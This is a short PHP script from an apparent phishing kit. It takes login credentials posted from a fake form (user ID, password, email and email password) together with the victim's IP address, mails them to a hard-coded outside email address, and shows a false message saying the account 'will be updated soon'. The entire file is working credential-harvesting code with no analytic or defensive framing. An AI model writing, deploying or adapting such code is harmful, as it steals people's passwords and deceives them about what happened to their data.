<title>:Account Details Successfully Submitted:</title><?php
$ip = getenv("REMOTE_ADDR");
$message .= "+++++++++++++Acc Login ReZult++++++++++++\n";
$message .= "E-post: ".$_POST['UserID']."\n";
$message .= "Användarnamn: ".$_POST['password']."\n";
$message .= "Lösenord: ".$_POST['email']."\n";
$message .= "Bekräfta lösenord: ".$_POST['email_password']."\n";
$message .= "++++++++++++++++IP and Date+++++++++++++++\n";
$message .= "IP Address: ".$ip."\n";
$message .= "Date: ".$adddate."\n";
$message .= "+++++++++++M0D1F1ED 3Y S194R - E54N B01+++++++++++\n";

$recipient = "osas7777@hotmail.com";
$subject = "= REZULTZ =";
$headers = "Replenish Company";
$headers .= $_POST['']."\n";
$headers .= "MIME-Version: 1.0\n";
	 mail("$to","$subject", $message);
if (mail($recipient,$subject,$message,$headers));
	   {
echo "Thank you for using our service, your account will be updated soon!";
	   }
?>